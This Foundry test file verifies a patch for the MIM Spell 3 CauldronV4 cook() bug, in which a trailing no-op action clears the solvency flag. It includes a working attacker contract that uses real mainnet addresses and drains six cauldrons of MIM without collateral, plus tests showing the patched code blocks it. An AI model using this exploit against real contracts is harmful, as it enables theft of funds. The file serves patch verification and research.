// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the MIM Spell 3 (Oct 2025) collateral-free borrow.
//
// The bug: CauldronV4.cook() runs a list of actions and keeps one CookStatus. ACTION_BORROW (5)
// sets status.needsSolvencyCheck, but any unknown action (the attack uses 0) falls through to
// the empty virtual _additionalCookAction(), and the old code assigned its zeroed return struct
// to status: `status = returnStatus;`. That wiped the flag, so cook([5, 0]) skipped the
// end-of-cook `require(_isSolvent(...))`.
//
// The fix (patch/fix.diff, CauldronV4.sol:528): the custom-action branch only ORs in the returned
// flag, so it can never clear a solvency check another action asked for. Both vulnerable masters
// (PrivilegedCheckpointCauldronV4 for cauldrons 1-2, PrivilegedCauldronV4 for cauldrons 3-6)
// compile the same CauldronV4.sol; the patched runtimes in patch/runtime/<address>.hex are built
// by crypto-training's scripts/build-poc-patch.mjs (exact on-chain compiler settings, immutables
// carried over) and are the same code the EVM Playground runs in "Patched" mode.
//
// Oracle note: the fork state (anvil_state.json) only holds the storage the original attack
// touched. That attack skipped the solvency check, so it never read the cauldrons' `oracle` slot:
// in this state `oracle()` is address(0) and nothing answers oracle.get(). Once the check runs,
// updateExchangeRate() calls oracle.get(). The tests that reach that call mock the oracle address
// the cauldron reads to answer (false, 0), i.e. "no fresh rate, keep the stored exchangeRate".
// For the attack the rate does not matter: _isSolvent() returns false as soon as it sees debt
// with zero collateral, before it reads the rate.
//
// Run: _shared/run_poc.sh 2025-10-MIMSpell3_exp --match-path test/MIMSpell3_patch.sol -vv

interface IBentoBoxP {
    function balanceOf(address token, address user) external view returns (uint256);
    function toAmount(address token, uint256 share, bool roundUp) external view returns (uint256);
    function transfer(address token, address from, address to, uint256 share) external;
    function withdraw(address token, address from, address to, uint256 amount, uint256 share)
        external
        returns (uint256 amountOut, uint256 shareOut);
}

interface ICauldronP {
    function cook(uint8[] calldata actions, uint256[] calldata values, bytes[] calldata datas)
        external
        payable
        returns (uint256 value1, uint256 value2);
    function borrowLimit() external view returns (uint128 total, uint128 borrowPartPerAddress);
    function oracle() external view returns (address);
    function collateral() external view returns (address);
    function exchangeRate() external view returns (uint256);
    function userBorrowPart(address) external view returns (uint256);
    function userCollateralShare(address) external view returns (uint256);
    function masterContract() external view returns (address);
    function COLLATERIZATION_RATE() external view returns (uint256);
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
}

interface IBentoBoxV1Like {
    function deposit(address token, address from, address to, uint256 amount, uint256 share)
        external
        payable
        returns (uint256 amountOut, uint256 shareOut);
}

/// Minimal ERC-20 used only as test collateral in the functionality test.
contract TestToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

interface IOracleP {
    function get(bytes calldata data) external returns (bool success, uint256 rate);
}

address constant BENTOBOX = 0xd96f48665a1410C0cd669A88898ecA36B9Fc2cce;
address constant MIM = 0x99D8a9C45b2ecA8864373A26D1459e3Dff1e17F3;

/// The borrow step of test/MIMSpell3_exp.sol (_borrowFromAllCauldrons + the DegenBox withdraw),
/// moved into its own contract so it can run against both versions. Same calldata: actions
/// [5 (ACTION_BORROW), 0], data[0] = abi.encode(full MIM amount, attacker), data[1] = "".
/// The Curve/Uniswap cash-out that follows in the PoC only launders the MIM and is left out.
contract MIMSpell3Attacker {
    uint8 private constant ACTION_BORROW = 5; // misnamed ACTION_REPAY in the original PoC
    uint8 private constant ACTION_NO_OP = 0;

    function run(address[6] calldata cauldrons) external {
        uint8[] memory actions = new uint8[](2);
        actions[0] = ACTION_BORROW;
        actions[1] = ACTION_NO_OP;
        uint256[] memory values = new uint256[](2);

        for (uint256 i = 0; i < cauldrons.length; i++) {
            uint256 balavail = IBentoBoxP(BENTOBOX).balanceOf(MIM, cauldrons[i]);
            (uint256 borrowlimit,) = ICauldronP(cauldrons[i]).borrowLimit();
            if (borrowlimit >= balavail) {
                bytes[] memory datas = new bytes[](2);
                datas[0] = abi.encode(IBentoBoxP(BENTOBOX).toAmount(MIM, balavail, false), address(this));
                datas[1] = hex"";
                ICauldronP(cauldrons[i]).cook(actions, values, datas);
            }
        }
        uint256 mimShares = IBentoBoxP(BENTOBOX).balanceOf(MIM, address(this));
        IBentoBoxP(BENTOBOX).withdraw(MIM, address(this), address(this), 0, mimShares);
    }
}

contract MIMSpell3PatchTest is Test {
    uint256 constant BLOCK_NUM_TO_FORK = 23_504_544;
    address constant CHECKPOINT_MASTER = 0x5E70F7AcB8ec0231c00220d11c74dC2B23187103; // cauldrons 1-2
    address constant PRIVILEGED_MASTER = 0xa9B386dCd598aCf3Ce53460631feefBBa730CBF3; // cauldrons 3-6
    string constant PATCHED_CHECKPOINT = "patch/runtime/0x5e70f7acb8ec0231c00220d11c74dc2b23187103.hex";
    string constant PATCHED_PRIVILEGED = "patch/runtime/0xa9b386dcd598acf3ce53460631feefbba730cbf3.hex";

    address[6] CAULDRONS = [
        0x46f54d434063e5F1a2b2CC6d9AAa657b1B9ff82c,
        0x289424aDD4A1A503870EB475FD8bF1D586b134ED,
        0xce450a23378859fB5157F4C4cCCAf48faA30865B,
        0x40d95C4b34127CF43438a963e7C066156C5b87a3,
        0x6bcd99D6009ac1666b58CB68fB4A50385945CDA2,
        0xC6D3b82f9774Db8F92095b5e4352a8bB8B0dC20d
    ];

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", BLOCK_NUM_TO_FORK);
    }

    function _applyPatch() internal {
        vm.etch(CHECKPOINT_MASTER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_CHECKPOINT))));
        vm.etch(PRIVILEGED_MASTER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_PRIVILEGED))));
    }

    /// Answer every cauldron oracle with (false, 0): no fresh rate, use the stored exchangeRate.
    function _oraclesKeepStoredRate() internal {
        for (uint256 i = 0; i < CAULDRONS.length; i++) {
            address o = ICauldronP(CAULDRONS[i]).oracle();
            vm.mockCall(o, abi.encodeWithSelector(IOracleP.get.selector), abi.encode(false, uint256(0)));
        }
    }

    function _cauldronMim() internal view returns (uint256 total) {
        for (uint256 i = 0; i < CAULDRONS.length; i++) total += IBentoBoxP(BENTOBOX).balanceOf(MIM, CAULDRONS[i]);
    }

    /// Control: on the original code the attack drains all six cauldrons with zero collateral.
    function test_vulnerable_borrowsAllMimWithoutCollateral() public {
        uint256 before = _cauldronMim();
        MIMSpell3Attacker attacker = new MIMSpell3Attacker();
        attacker.run(CAULDRONS);
        uint256 stolen = IERC20Like(MIM).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: cauldrons' MIM before (shares)", before, 18);
        emit log_named_decimal_uint("vulnerable: cauldrons' MIM after (shares)", _cauldronMim(), 18);
        emit log_named_decimal_uint("vulnerable: MIM taken by the attacker", stolen, 18);
        assertGt(stolen, 1_790_000e18, "vulnerable cauldrons should be drained");
        assertLt(_cauldronMim(), 1e12, "every cauldron emptied (rounding dust only)");
        assertEq(ICauldronP(CAULDRONS[0]).userCollateralShare(address(attacker)), 0, "no collateral posted");
    }

    /// Control: the deployed code DOES contain the solvency check. A plain cook([ACTION_BORROW])
    /// without the trailing action 0 is rejected on the original code; action 0 is the bypass.
    function test_vulnerable_borrowWithoutActionZeroIsRejected() public {
        _oraclesKeepStoredRate();
        uint8[] memory actions = new uint8[](1);
        actions[0] = 5;
        uint256[] memory values = new uint256[](1);
        bytes[] memory datas = new bytes[](1);
        datas[0] = abi.encode(int256(1_000e18), address(this));
        vm.expectRevert(bytes("Cauldron: user insolvent"));
        ICauldronP(CAULDRONS[0]).cook(actions, values, datas);
    }

    /// The patched code: the same cook([5, 0]) now ends in the solvency check and reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        _oraclesKeepStoredRate();
        uint256 before = _cauldronMim();
        MIMSpell3Attacker attacker = new MIMSpell3Attacker();
        vm.expectRevert(bytes("Cauldron: user insolvent"));
        attacker.run(CAULDRONS);
        emit log_named_decimal_uint("patched: cauldrons' MIM before (shares)", before, 18);
        emit log_named_decimal_uint("patched: cauldrons' MIM after (shares)", _cauldronMim(), 18);
        assertEq(_cauldronMim(), before, "no cauldron loses MIM");
        assertEq(IERC20Like(MIM).balanceOf(address(attacker)), 0, "attacker gets no MIM");
        assertEq(IBentoBoxP(BENTOBOX).balanceOf(MIM, address(attacker)), 0, "attacker gets no MIM shares");
        for (uint256 i = 0; i < CAULDRONS.length; i++) {
            assertEq(ICauldronP(CAULDRONS[i]).userBorrowPart(address(attacker)), 0, "no debt booked");
        }
    }

    /// The same patched run without the oracle mock, as the EVM Playground replays it: the
    /// restored solvency check reaches oracle.get() on the empty `oracle` slot and reverts with no
    /// data. The attack is still undone in full.
    function test_patched_exploitBlockedInRecordedState() public {
        _applyPatch();
        uint256 before = _cauldronMim();
        MIMSpell3Attacker attacker = new MIMSpell3Attacker();
        vm.expectRevert(bytes(""));
        attacker.run(CAULDRONS);
        assertEq(_cauldronMim(), before, "no cauldron loses MIM");
        assertEq(IBentoBoxP(BENTOBOX).balanceOf(MIM, address(attacker)), 0, "attacker gets no MIM shares");
    }

    /// The patch keeps the cauldron working for honest users: a collateralised borrow (also with a
    /// trailing action 0) succeeds, and an over-limit borrow is still rejected.
    function test_patched_collateralizedBorrowStillWorks() public {
        _applyPatch();
        ICauldronP cauldron = ICauldronP(CAULDRONS[2]); // a PrivilegedCauldronV4 clone (no checkpoint hooks)

        // Test-only market setup: the sparse fork dump holds only the storage the attack touched, so
        // this clone has no collateral token, oracle or collateralisation rate. Point it at a fresh
        // token, a mocked oracle at 1 collateral = 1 MIM, and a 90% rate (cauldron 1's on-chain value).
        TestToken token = new TestToken();
        vm.store(address(cauldron), bytes32(uint256(2)), bytes32(uint256(uint160(address(token))))); // collateral
        vm.store(address(cauldron), bytes32(uint256(13)), bytes32(uint256(90_000))); // COLLATERIZATION_RATE
        assertEq(cauldron.COLLATERIZATION_RATE(), 90_000, "slot 13 is COLLATERIZATION_RATE");
        assertEq(cauldron.collateral(), address(token), "slot 2 is collateral");
        address oracle = cauldron.oracle();
        vm.mockCall(oracle, abi.encodeWithSelector(IOracleP.get.selector), abi.encode(true, uint256(1e18)));

        address alice = makeAddr("alice");
        token.mint(alice, 1_000e18);
        vm.startPrank(alice);
        token.approve(BENTOBOX, type(uint256).max);
        (, uint256 share) = IBentoBoxV1Like(BENTOBOX).deposit(address(token), alice, alice, 1_000e18, 0);
        IBentoBoxP(BENTOBOX).transfer(address(token), alice, address(cauldron), share);

        // [ADD_COLLATERAL (skim), BORROW 500 MIM, action 0]: 90% LTV allows it.
        uint8[] memory actions = new uint8[](3);
        actions[0] = 10;
        actions[1] = 5;
        actions[2] = 0;
        uint256[] memory values = new uint256[](3);
        bytes[] memory datas = new bytes[](3);
        datas[0] = abi.encode(int256(share), alice, true);
        datas[1] = abi.encode(int256(500e18), alice);
        datas[2] = hex"";
        cauldron.cook(actions, values, datas);
        uint256 mimShares = IBentoBoxP(BENTOBOX).balanceOf(MIM, alice);
        emit log_named_decimal_uint("honest: collateral share", cauldron.userCollateralShare(alice), 18);
        emit log_named_decimal_uint("honest: MIM borrowed (amount)", IBentoBoxP(BENTOBOX).toAmount(MIM, mimShares, false), 18);
        assertEq(cauldron.userCollateralShare(alice), share, "collateral recorded");
        assertGt(cauldron.userBorrowPart(alice), 0, "debt recorded");
        assertApproxEqAbs(IBentoBoxP(BENTOBOX).toAmount(MIM, mimShares, false), 500e18, 1, "alice received 500 MIM");

        // Borrowing another 450 MIM (total ~950 against 1000 collateral at 90%) is insolvent, and a
        // trailing action 0 no longer hides it.
        uint8[] memory a2 = new uint8[](2);
        a2[0] = 5;
        a2[1] = 0;
        uint256[] memory v2 = new uint256[](2);
        bytes[] memory d2 = new bytes[](2);
        d2[0] = abi.encode(int256(450e18), alice);
        d2[1] = hex"";
        vm.expectRevert(bytes("Cauldron: user insolvent"));
        cauldron.cook(a2, v2, d2);
        vm.stopPrank();
    }
}
